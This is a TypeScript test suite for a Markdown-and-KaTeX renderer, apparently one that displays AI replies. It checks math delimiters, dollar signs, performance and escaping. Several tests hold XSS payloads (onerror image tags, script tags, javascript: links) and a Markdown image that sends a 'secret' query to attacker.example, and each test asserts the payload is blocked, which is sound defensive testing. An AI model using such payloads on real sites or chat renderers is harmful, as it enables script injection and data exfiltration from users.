import { test } from "node:test";
import assert from "node:assert/strict";
import katex from "katex";
import MarkdownIt from "markdown-it";

// public/render.js is browser code; load it from the package root, not from dist-test.
const { createRenderer } = (await import(new URL("../../public/render.js", import.meta.url).href)) as {
  createRenderer(libs: { MarkdownIt: unknown; katex: unknown }): (text: string) => string;
};
const render = createRenderer({ MarkdownIt, katex });
const count = (html: string, re: RegExp) => (html.match(re) ?? []).length;
const INLINE = /class="katex"/g;
const DISPLAY = /class="katex-display"/g;

test("inline $...$ renders as inline math", () => {
  const html = render("Let $x^2 + 1$ be positive.");
  assert.equal(count(html, INLINE), 1);
  assert.equal(count(html, DISPLAY), 0);
  assert.match(html, /Let /);
});

test("$$...$$ renders as display math, also right after a line of text", () => {
  const html = render("**1. Divide by $a$:**\n$$x^2 + \\frac{b}{a}x = 0$$");
  assert.equal(count(html, DISPLAY), 1);
  assert.match(html, /<strong>/);
});

test("$$ block over several lines renders as display math", () => {
  assert.equal(count(render("$$\nx = 1\n$$"), DISPLAY), 1);
});

test("\\(...\\) and \\[...\\] are math too", () => {
  const html = render("Inline \\(a+b\\) and display:\n\\[c+d\\]");
  assert.equal(count(html, DISPLAY), 1);
  assert.equal(count(html, INLINE), 2); // the display wrapper also holds a .katex span
});

test("dollar amounts stay plain text", () => {
  const html = render("It costs $5 and $10 today.");
  assert.equal(count(html, INLINE), 0);
  assert.match(html, /\$5 and \$10/);
});

test("escaped \\$ stays a dollar sign", () => {
  const html = render("Price: \\$3 and $y$");
  assert.match(html, /Price: \$3/);
  assert.equal(count(html, INLINE), 1);
});

test("underscores inside math are not emphasis", () => {
  const html = render("$a_1 + b_1$ and $c_1$");
  assert.equal(count(html, INLINE), 2);
  assert.doesNotMatch(html, /<em>/);
});

test("math in code stays literal", () => {
  const html = render("Type `$x$` here");
  assert.equal(count(html, INLINE), 0);
  assert.match(html, /<code>\$x\$<\/code>/);
});

test("broken LaTeX does not throw and shows an error span", () => {
  const html = render("Bad: $\\frac{1}{$ end");
  assert.match(html, /katex-error/);
});

test("unclosed $$ mid-stream shows as text", () => {
  const html = render("Next step:\n$$x^2 + \\frac{b}");
  assert.equal(count(html, INLINE), 0);
  assert.match(html, /\$\$x\^2/);
});

test("raw HTML from the model is escaped, never rendered", () => {
  const html = render('<img src=x onerror="alert(1)"> and <script>alert(2)</script>');
  assert.doesNotMatch(html, /<img|<script/);
  assert.match(html, /&lt;img/);
});

test("javascript: links are not rendered as links", () => {
  assert.doesNotMatch(render("[click](javascript:alert(1))"), /href="javascript/);
});

test("HTML inside LaTeX is escaped by KaTeX", () => {
  const html = render("$\\text{<img src=x onerror=alert(1)>}$");
  assert.doesNotMatch(html, /<img/);
});

test("Markdown lists and paragraphs render", () => {
  const html = render("Roots:\n\n- $\\Delta > 0$: two\n- $\\Delta = 0$: one");
  assert.equal(count(html, /<li>/g), 2);
  assert.equal(count(html, INLINE), 2);
});

// ---- regressions from the pre-merge review ----

test("a price $ does not pair with a later math $", () => {
  const html = render("It costs $5. Let $x$ be a var.");
  assert.doesNotMatch(html, /katex-error/);
  assert.equal(count(html, INLINE), 1);
  assert.match(html, /costs \$5\. Let /);
});

test("Markdown images are not rendered, so replies cannot fetch outside URLs", () => {
  assert.doesNotMatch(render("![](https://attacker.example/?q=secret)"), /<img/);
});

test("each formula is rendered by KaTeX once, not on every repaint", () => {
  let calls = 0;
  const spy = { renderToString: (...a: unknown[]) => (calls++, (katex.renderToString as (...x: unknown[]) => string)(...a)) };
  const r = createRenderer({ MarkdownIt, katex: spy });
  const text = "$a$ and\n$$b$$";
  r(text);
  r(text);
  r(text + " more");
  assert.equal(calls, 2);
});

test("many unclosed openers render in linear time", () => {
  for (const text of ["$a ".repeat(8000), "x$1".repeat(8000), "\\(a ".repeat(8000)]) {
    const t0 = performance.now();
    render(text);
    const ms = performance.now() - t0;
    assert.ok(ms < 150, `${JSON.stringify(text.slice(0, 6))}x8000 took ${ms.toFixed(0)} ms`);
  }
});

test("multi-line $$ block with a line starting '-' stays one equation", () => {
  const html = render("$$\nx\n- y\n$$");
  assert.equal(count(html, DISPLAY), 1);
  assert.doesNotMatch(html, /<li>/);
});

test("multi-line $$ block with a blank line stays one equation", () => {
  assert.equal(count(render("$$\na = b\n\nc = d\n$$"), DISPLAY), 1);
});

test("multi-line \\[ block renders as display math", () => {
  assert.equal(count(render("Then\n\\[\nx = 1\n\\]\ndone"), DISPLAY), 1);
});

test("escaped brackets inside a line stay text", () => {
  const html = render("Use arr\\[0\\] here");
  assert.equal(count(html, DISPLAY), 0);
  assert.match(html, /arr\[0\] here/);
});

test("a $ inside link text does not stop math later in the paragraph", () => {
  for (const text of ["[$a](u) $b$", "[costs $5](u) and $x$", "[x $a](u) and $b$"]) {
    assert.equal(count(render(text), INLINE), 1, text);
  }
});

test("multi-line $$ block with a blank line inside a list item stays one equation", () => {
  assert.equal(count(render("- $$\n  a\n\n  b\n  $$"), DISPLAY), 1);
});

test("links: false renders link text without an anchor", () => {
  const r = createRenderer({ MarkdownIt, katex, links: false } as any);
  const html = r("See [the docs](https://evil.example) and https://evil.example/x");
  assert.doesNotMatch(html, /<a /);
  assert.match(html, /the docs/);
});

test("links stay on by default", () => {
  assert.match(render("[a](https://example.com)"), /<a href="https:\/\/example.com">/);
});
